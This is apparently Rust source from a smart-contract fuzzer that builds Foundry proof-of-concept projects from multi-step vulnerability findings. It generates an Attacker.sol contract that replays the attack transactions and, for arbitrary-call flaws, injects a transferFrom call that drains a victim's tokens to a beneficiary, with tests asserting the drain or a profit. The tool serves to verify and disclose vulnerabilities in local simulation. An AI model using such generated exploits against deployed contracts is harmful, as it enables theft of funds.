//! Multi-step Foundry harness synthesis (`src/Attacker.sol` + `test/PoC.t.sol`).
//!
//! When a confirmed witness spans multiple transactions (`poc.steps.len() >= 2`),
//! synthesizes a self-contained `src/Attacker.sol` sequence driver and a matching
//! `test/PoC.t.sol` harness that configures prestate/deployments, runs every step
//! in order, and verifies concrete impact (ERC-20 token balance check when the
//! final call fits the `MockERC20` model, or concrete state-change / non-reverting
//! witness reproduction across all 23 vulnerability families).

use std::fmt::Write as _;

use alloy_primitives::U256;
use loom_fuzz_bridge::detect::VulnFamily;
use loom_fuzz_oracle::{hex_addr, hex_word, Poc, TxStep, GOAL_KIND_ECON};

use crate::profit::build_fork_profit_artifacts;
use crate::sol::{
    addr_expr, foundry_toml, hex_literal, ierc20_sol, mapping_slot_addr, mock_erc20_sol,
    nested_mapping_slot_addr, render_deploy_etches, render_prestate_stores,
    render_step_env_advances, run_sh, u256_hex64, vm_sol, ProjectArtifacts, VM_ADDRESS,
};
use crate::synth::{
    encode_with_selector, find_target_slot, head_words_of, parse_head_shape,
    rewrite_prestate_for_mock_asset, ExploitParams, PocgenError,
};

/// Builds a multi-step Foundry PoC project (`src/Attacker.sol` + `test/PoC.t.sol`,
/// or fork-direct `test/Profit.t.sol` when `fork == true`).
pub(crate) fn build_l3_artifacts(
    poc: &Poc,
    steps: &[TxStep],
    runtime_code: &[u8],
    fork: bool,
    prestate: &[(U256, U256)],
    contract: [u8; 20],
    params: &ExploitParams,
) -> Result<ProjectArtifacts, PocgenError> {
    if fork {
        return build_fork_profit_artifacts(poc, steps, contract);
    }

    let has_env_deltas = steps
        .iter()
        .any(|s| s.timestamp_delta > 0 || s.block_delta > 0);

    // Attempt structured MockERC20 impact synthesis on ArbitraryCall / UncheckedCall
    // when the final step has a clean target slot matching the convicting call and no warp/roll.
    if poc.goal_kind != GOAL_KIND_ECON
        && !has_env_deltas
        && matches!(
            poc.hit_meta.family,
            VulnFamily::ArbitraryCall | VulnFamily::UncheckedCall
        )
    {
        if let Some(artifacts) = try_build_l3_erc20_artifacts(
            poc,
            steps,
            runtime_code,
            prestate,
            contract,
            params,
        )? {
            return Ok(artifacts);
        }
    }

    // Generalized multi-step sequence driver for econ goals and all 23 vulnerability families.
    build_l3_general_artifacts(poc, steps, runtime_code, prestate, contract, params)
}

fn try_build_l3_erc20_artifacts(
    poc: &Poc,
    steps: &[TxStep],
    runtime_code: &[u8],
    prestate: &[(U256, U256)],
    contract: [u8; 20],
    params: &ExploitParams,
) -> Result<Option<ProjectArtifacts>, PocgenError> {
    let Some(convicting) = &poc.evidence.convicting_call else {
        return Ok(None);
    };
    let Ok(evidence_target) = hex_addr(&convicting.to) else {
        return Ok(None);
    };
    let last_idx = steps.len() - 1;
    let last_step = &steps[last_idx];
    let Ok(shape) = parse_head_shape(&last_step.calldata) else {
        return Ok(None);
    };
    let Some(target_slot) = find_target_slot(&shape, evidence_target) else {
        return Ok(None);
    };
    let Some(tail_slot) = shape.tail_slot else {
        return Ok(None);
    };
    if target_slot == tail_slot {
        return Ok(None);
    }

    // Build `src/Attacker.sol` executing setup steps verbatim and payload step with
    // `abi.encodeCall(IERC20.transferFrom, (victim, beneficiary, amount))`.
    let mut attacker_sol = String::new();
    let _ = writeln!(attacker_sol, "// SPDX-License-Identifier: MIT");
    let _ = writeln!(attacker_sol, "pragma solidity ^0.8.19;\n");
    let _ = writeln!(attacker_sol, "import \"./IERC20.sol\";\n");
    let _ = writeln!(attacker_sol, "contract Attacker {{");
    let _ = writeln!(attacker_sol, "    address public immutable victim;");
    let _ = writeln!(attacker_sol, "    address public immutable asset;");
    let _ = writeln!(attacker_sol, "    address public immutable beneficiary;\n");
    let _ = writeln!(
        attacker_sol,
        "    constructor(address _victim, address _asset, address _beneficiary) {{"
    );
    let _ = writeln!(attacker_sol, "        victim = _victim;");
    let _ = writeln!(attacker_sol, "        asset = _asset;");
    let _ = writeln!(attacker_sol, "        beneficiary = _beneficiary;");
    let _ = writeln!(attacker_sol, "    }}\n");
    let _ = writeln!(attacker_sol, "    function attack(uint256 amount) external payable {{");

    for (idx, step) in steps.iter().enumerate() {
        let val = U256::from_be_bytes(step.value);
        let target_expr = if step.target == contract {
            "victim".to_string()
        } else {
            addr_expr(step.target)
        };
        if idx < last_idx {
            let data_expr = render_step_data_expr(&step.calldata, None);
            if val == U256::ZERO {
                let _ = writeln!(
                    attacker_sol,
                    "        (bool ok_{idx}, ) = {target_expr}.call({data_expr});"
                );
            } else {
                let _ = writeln!(
                    attacker_sol,
                    "        (bool ok_{idx}, ) = {target_expr}.call{{value: uint256({})}}({data_expr});",
                    u256_hex64(val),
                );
            }
            let _ = writeln!(
                attacker_sol,
                "        require(ok_{idx}, \"setup step {idx} failed\");"
            );
        } else {
            let _ = writeln!(
                attacker_sol,
                "        bytes memory req = abi.encodeCall(IERC20.transferFrom, (victim, beneficiary, amount));"
            );
            let head = head_words_of(&shape);
            let mut arg_exprs = Vec::with_capacity(head.len());
            for (slot_idx, w) in head.iter().enumerate() {
                if slot_idx == target_slot {
                    arg_exprs.push("asset".to_string());
                } else if slot_idx == tail_slot {
                    arg_exprs.push("req".to_string());
                } else {
                    arg_exprs.push(format!("uint256({})", u256_hex64(*w)));
                }
            }
            let payload_expr = encode_with_selector(shape.selector, &arg_exprs);
            if val == U256::ZERO {
                let _ = writeln!(
                    attacker_sol,
                    "        (bool ok_{idx}, ) = {target_expr}.call({payload_expr});"
                );
            } else {
                let _ = writeln!(
                    attacker_sol,
                    "        (bool ok_{idx}, ) = {target_expr}.call{{value: uint256({})}}({payload_expr});",
                    u256_hex64(val),
                );
            }
            let _ = writeln!(
                attacker_sol,
                "        require(ok_{idx}, \"payload step failed\");"
            );
        }
    }
    let _ = writeln!(attacker_sol, "    }}");
    let _ = writeln!(attacker_sol, "}}");

    // Prestate rewriting for MockERC20 address if registry mapping referenced old target.
    let deploy_etches = render_deploy_etches(&poc.deployments)?;
    let total_value: U256 = steps
        .iter()
        .fold(U256::ZERO, |acc, s| acc.saturating_add(U256::from_be_bytes(s.value)));

    let mut test_sol = String::new();
    let _ = writeln!(test_sol, "// SPDX-License-Identifier: MIT");
    let _ = writeln!(test_sol, "pragma solidity ^0.8.19;\n");
    let _ = writeln!(test_sol, "import \"../src/Vm.sol\";");
    let _ = writeln!(test_sol, "import \"../src/MockERC20.sol\";");
    let _ = writeln!(test_sol, "import \"../src/Attacker.sol\";\n");
    let _ = writeln!(test_sol, "contract PoCTest {{");
    let _ = writeln!(test_sol, "    Vm internal constant vm = Vm({VM_ADDRESS});");
    let _ = writeln!(test_sol, "    address internal constant VICTIM = {};", addr_expr(contract));
    let _ = writeln!(test_sol, "    address internal constant BENEFICIARY = {};", addr_expr(params.attacker));
    let _ = writeln!(
        test_sol,
        "    uint256 internal constant BALANCE = uint256({});\n",
        u256_hex64(params.balance),
    );
    let _ = writeln!(test_sol, "    MockERC20 internal token;");
    let _ = writeln!(test_sol, "    Attacker internal attacker;\n");
    let _ = writeln!(test_sol, "    function setUp() public {{");
    let _ = writeln!(test_sol, "        token = new MockERC20();");
    let _ = writeln!(test_sol, "        token.mint(VICTIM, BALANCE);");
    let _ = writeln!(test_sol, "        vm.etch(VICTIM, {});", hex_literal(runtime_code));
    if !deploy_etches.is_empty() {
        test_sol.push_str(&deploy_etches);
    }
    test_sol.push_str(&render_prestate_stores("VICTIM", prestate));
    // Mirror any prestate mapping slot keyed on `evidence_target` onto `address(token)`.
    test_sol.push_str(&rewrite_prestate_for_mock_asset(
        "VICTIM",
        "address(token)",
        evidence_target,
        prestate,
    ));
    // Grant allowance[VICTIM][VICTIM] = BALANCE in MockERC20 (slot 1).
    let allow_slot = nested_mapping_slot_addr(contract, contract, U256::from(1u64));
    let _ = writeln!(
        test_sol,
        "        vm.store(address(token), bytes32(uint256({})), bytes32(BALANCE));",
        u256_hex64(allow_slot),
    );
    let _ = writeln!(
        test_sol,
        "        attacker = new Attacker(VICTIM, address(token), BENEFICIARY);"
    );
    if total_value > U256::ZERO {
        let _ = writeln!(
            test_sol,
            "        vm.deal(address(this), uint256({}) + 1 ether);",
            u256_hex64(total_value),
        );
    }
    let _ = writeln!(test_sol, "    }}\n");
    let _ = writeln!(test_sol, "    function testExploit() public {{");
    let _ = writeln!(
        test_sol,
        "        require(token.balanceOf(VICTIM) == BALANCE, \"setup balance mismatch\");"
    );
    if total_value > U256::ZERO {
        let _ = writeln!(
            test_sol,
            "        attacker.attack{{value: uint256({})}}(BALANCE);",
            u256_hex64(total_value),
        );
    } else {
        let _ = writeln!(test_sol, "        attacker.attack(BALANCE);");
    }
    let _ = writeln!(
        test_sol,
        "        require(token.balanceOf(VICTIM) == 0, \"victim balance not drained\");"
    );
    let _ = writeln!(
        test_sol,
        "        require(token.balanceOf(BENEFICIARY) == BALANCE, \"beneficiary balance mismatch\");"
    );
    let _ = writeln!(test_sol, "    }}");
    let _ = writeln!(test_sol, "}}");

    // Suppress unused helper warning if mapping_slot_addr isn't directly called here.
    let _ = mapping_slot_addr;

    let readme = format!(
        "# Loom Fuzz Multi-Step Foundry Verification (L3 ERC-20 Model)\n\n\
         - Family: `{:?}` (`{}`)\n\
         - Victim: `{}`\n\
         - Steps: `{}`\n\
         - Evidence: {}\n",
        poc.hit_meta.family,
        poc.hit_meta.predicate,
        poc.contract_addr,
        steps.len(),
        poc.evidence.summary,
    );

    Ok(Some(ProjectArtifacts {
        foundry_toml: foundry_toml(false),
        run_sh: Some(run_sh(poc, false)),
        readme_md: readme,
        extra_src: vec![
            ("Vm.sol".into(), vm_sol()),
            ("IERC20.sol".into(), ierc20_sol()),
            ("MockERC20.sol".into(), mock_erc20_sol()),
            ("Attacker.sol".into(), attacker_sol),
        ],
        extra_test: vec![("PoC.t.sol".into(), test_sol)],
    }))
}

/// Generalized multi-step Foundry verification harness supporting `econ` goals and all 23 families.
pub(crate) fn build_l3_general_artifacts(
    poc: &Poc,
    steps: &[TxStep],
    runtime_code: &[u8],
    prestate: &[(U256, U256)],
    contract: [u8; 20],
    _params: &ExploitParams,
) -> Result<ProjectArtifacts, PocgenError> {
    let deploy_etches = render_deploy_etches(&poc.deployments)?;
    let is_econ = poc.goal_kind == GOAL_KIND_ECON;
    let last_caller = steps.last().map(|s| s.caller).unwrap_or([0xaa; 20]);
    let coalition: Vec<[u8; 20]> = poc
        .econ_valuation
        .as_ref()
        .filter(|v| !v.coalition.is_empty())
        .map(|v| v.coalition.clone())
        .unwrap_or_else(|| vec![last_caller]);
    let econ_tokens: Vec<[u8; 20]> = poc
        .econ_valuation
        .as_ref()
        .map(|v| {
            let mut ts = Vec::new();
            for liq in &v.token_liquidations {
                if liq.token != [0u8; 20] && !ts.contains(&liq.token) {
                    ts.push(liq.token);
                }
            }
            ts
        })
        .unwrap_or_default();

    // Build `src/Attacker.sol` sequence driver.
    let mut attacker_sol = String::new();
    let _ = writeln!(attacker_sol, "// SPDX-License-Identifier: MIT");
    let _ = writeln!(attacker_sol, "pragma solidity ^0.8.19;\n");
    let _ = writeln!(attacker_sol, "contract Attacker {{");
    let _ = writeln!(attacker_sol, "    address public immutable victim;\n");
    let _ = writeln!(attacker_sol, "    constructor(address _victim) {{");
    let _ = writeln!(attacker_sol, "        victim = _victim;");
    let _ = writeln!(attacker_sol, "    }}\n");
    let _ = writeln!(attacker_sol, "    receive() external payable {{}}\n");
    let _ = writeln!(
        attacker_sol,
        "    function execStep(address target, bytes calldata data) external payable returns (bool ok, bytes memory ret) {{"
    );
    let _ = writeln!(
        attacker_sol,
        "        (ok, ret) = target.call{{value: msg.value}}(data);"
    );
    let _ = writeln!(attacker_sol, "    }}");
    let _ = writeln!(attacker_sol, "}}");

    let write_slot: Option<U256> = poc
        .evidence
        .convicting_write_slot
        .as_deref()
        .and_then(|s| hex_word(s).ok())
        .map(U256::from_be_bytes);

    let mut test_sol = String::new();
    let _ = writeln!(test_sol, "// SPDX-License-Identifier: MIT");
    let _ = writeln!(test_sol, "pragma solidity ^0.8.19;\n");
    let _ = writeln!(test_sol, "import \"../src/Vm.sol\";");
    let _ = writeln!(test_sol, "import \"../src/Attacker.sol\";\n");
    let _ = writeln!(
        test_sol,
        "/// Multi-step witness verification test for family `{:?}` (`{}`).",
        poc.hit_meta.family, poc.hit_meta.predicate
    );
    let _ = writeln!(test_sol, "contract PoCTest {{");
    let _ = writeln!(test_sol, "    Vm internal constant vm = Vm({VM_ADDRESS});");
    let _ = writeln!(test_sol, "    address internal constant VICTIM = {};", addr_expr(contract));
    let _ = writeln!(test_sol, "    Attacker internal driver;\n");
    let _ = writeln!(test_sol, "    function setUp() public {{");
    let _ = writeln!(test_sol, "        vm.etch(VICTIM, {});", hex_literal(runtime_code));
    if !deploy_etches.is_empty() {
        test_sol.push_str(&deploy_etches);
    }
    test_sol.push_str(&render_prestate_stores("VICTIM", prestate));
    if let Some(fork) = &poc.fork {
        if fork.block_number > 0 {
            let _ = writeln!(test_sol, "        vm.roll({});", fork.block_number);
        }
        if fork.timestamp > 0 {
            let _ = writeln!(test_sol, "        vm.warp({});", fork.timestamp);
        }
    }
    let mut dealt = Vec::new();
    for step in steps {
        let val = U256::from_be_bytes(step.value);
        if val > U256::ZERO && !dealt.contains(&step.caller) {
            dealt.push(step.caller);
            let _ = writeln!(
                test_sol,
                "        vm.deal({}, uint256({}) + 10 ether);",
                addr_expr(step.caller),
                u256_hex64(val),
            );
        }
    }
    let _ = writeln!(test_sol, "        driver = new Attacker(VICTIM);");
    if is_econ {
        // Fund VICTIM in local non-fork mode when econ goal drains ETH from VICTIM.
        let _ = writeln!(test_sol, "        if (VICTIM.balance == 0) {{ vm.deal(VICTIM, 10 ether); }}");
    }
    let _ = writeln!(test_sol, "    }}\n");

    if is_econ {
        let _ = writeln!(test_sol, "    function _coalitionEthBalance() internal view returns (uint256 total) {{");
        for &m in &coalition {
            let _ = writeln!(test_sol, "        total += {}.balance;", addr_expr(m));
        }
        let _ = writeln!(test_sol, "    }}\n");
        let _ = writeln!(test_sol, "    function _erc20Balance(address asset, address who) internal view returns (bool ok, uint256 bal) {{");
        let _ = writeln!(test_sol, "        (bool s, bytes memory r) = asset.staticcall{{gas: 100_000}}(abi.encodeWithSelector(0x70a08231, who));");
        let _ = writeln!(test_sol, "        if (!s || r.length != 32) return (false, 0);");
        let _ = writeln!(test_sol, "        return (true, abi.decode(r, (uint256)));");
        let _ = writeln!(test_sol, "    }}\n");
    }

    let _ = writeln!(test_sol, "    function testMultiStepWitness() public {{");
    if is_econ {
        let _ = writeln!(test_sol, "        uint256 ethBefore = _coalitionEthBalance();");
        if !econ_tokens.is_empty() {
            let _ = writeln!(
                test_sol,
                "        bool[] memory tokOk = new bool[]({});",
                econ_tokens.len()
            );
            let _ = writeln!(
                test_sol,
                "        uint256[] memory tokBefore = new uint256[]({});",
                econ_tokens.len()
            );
            for (i, &tok) in econ_tokens.iter().enumerate() {
                let _ = writeln!(
                    test_sol,
                    "        (tokOk[{i}], tokBefore[{i}]) = _erc20Balance({}, {});",
                    addr_expr(tok),
                    addr_expr(last_caller),
                );
            }
        }
    }
    if let Some(slot) = write_slot {
        let _ = writeln!(
            test_sol,
            "        bytes32 slotValBefore = vm.load(VICTIM, bytes32(uint256({})));",
            u256_hex64(slot),
        );
    }
    for (idx, step) in steps.iter().enumerate() {
        let val = U256::from_be_bytes(step.value);
        let target_expr = if step.target == contract {
            "VICTIM".to_string()
        } else {
            addr_expr(step.target)
        };
        test_sol.push_str(&render_step_env_advances("        ", step));
        let caller_expr = addr_expr(step.caller);
        let _ = writeln!(test_sol, "        vm.prank({caller_expr}, {caller_expr});");
        if val == U256::ZERO {
            let _ = writeln!(
                test_sol,
                "        (bool ok_{idx}, ) = {target_expr}.call({});",
                hex_literal(&step.calldata),
            );
        } else {
            let _ = writeln!(
                test_sol,
                "        (bool ok_{idx}, ) = {target_expr}.call{{value: uint256({})}}({});",
                u256_hex64(val),
                hex_literal(&step.calldata),
            );
        }
        let _ = writeln!(
            test_sol,
            "        require(ok_{idx}, \"step {idx} reverted\");"
        );
    }
    if is_econ {
        let _ = writeln!(test_sol, "        uint256 ethAfter = _coalitionEthBalance();");
        let _ = writeln!(test_sol, "        bool econProfited = ethAfter > ethBefore;");
        for (i, &tok) in econ_tokens.iter().enumerate() {
            let _ = writeln!(test_sol, "        if (tokOk[{i}]) {{");
            let _ = writeln!(
                test_sol,
                "            (, uint256 balAfter) = _erc20Balance({}, {});",
                addr_expr(tok),
                addr_expr(last_caller),
            );
            let _ = writeln!(
                test_sol,
                "            if (balAfter > tokBefore[{i}]) {{ econProfited = true; }}"
            );
            let _ = writeln!(test_sol, "        }}");
        }
        let _ = writeln!(
            test_sol,
            "        require(econProfited, \"econ goal requires strictly positive ETH/token profit delta\");"
        );
    }
    if let Some(slot) = write_slot {
        let _ = writeln!(
            test_sol,
            "        bytes32 slotValAfter = vm.load(VICTIM, bytes32(uint256({})));",
            u256_hex64(slot),
        );
        let _ = writeln!(
            test_sol,
            "        require(slotValAfter != slotValBefore || slotValAfter != bytes32(0), \"expected state mutation\");"
        );
    }
    let _ = writeln!(test_sol, "    }}");
    let _ = writeln!(test_sol, "}}");

    let readme = format!(
        "# Loom Fuzz Multi-Step Foundry Verification\n\n\
         - Family: `{:?}` (`{}`)\n\
         - Contract: `{}`\n\
         - Steps: `{}`\n\
         - Evidence: {}\n",
        poc.hit_meta.family,
        poc.hit_meta.predicate,
        poc.contract_addr,
        steps.len(),
        poc.evidence.summary,
    );

    Ok(ProjectArtifacts {
        foundry_toml: foundry_toml(false),
        run_sh: Some(run_sh(poc, false)),
        readme_md: readme,
        extra_src: vec![
            ("Vm.sol".into(), vm_sol()),
            ("Attacker.sol".into(), attacker_sol),
        ],
        extra_test: vec![("PoC.t.sol".into(), test_sol)],
    })
}

fn render_step_data_expr(calldata: &[u8], _shape_override: Option<()>) -> String {
    hex_literal(calldata)
}
